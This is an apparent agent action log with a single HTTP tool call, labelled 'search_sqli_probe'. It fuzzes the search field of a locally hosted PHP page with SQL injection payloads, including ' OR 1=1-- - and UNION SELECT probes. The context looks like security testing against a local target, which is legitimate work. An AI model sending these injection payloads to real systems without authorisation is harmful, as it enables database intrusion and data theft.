# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"form":{"search":"{{params(payload)}}"},"fuzztag":true,"max-requests":4,"url":"http://127.0.0.1:8081/sku_search.php","variables":{"payload":["test","' OR 1=1-- -","' UNION SELECT NULL-- -","x' UNION SELECT 1,2,3,4,5,6-- -"]}},"identifier":"search_sqli_probe"}
```

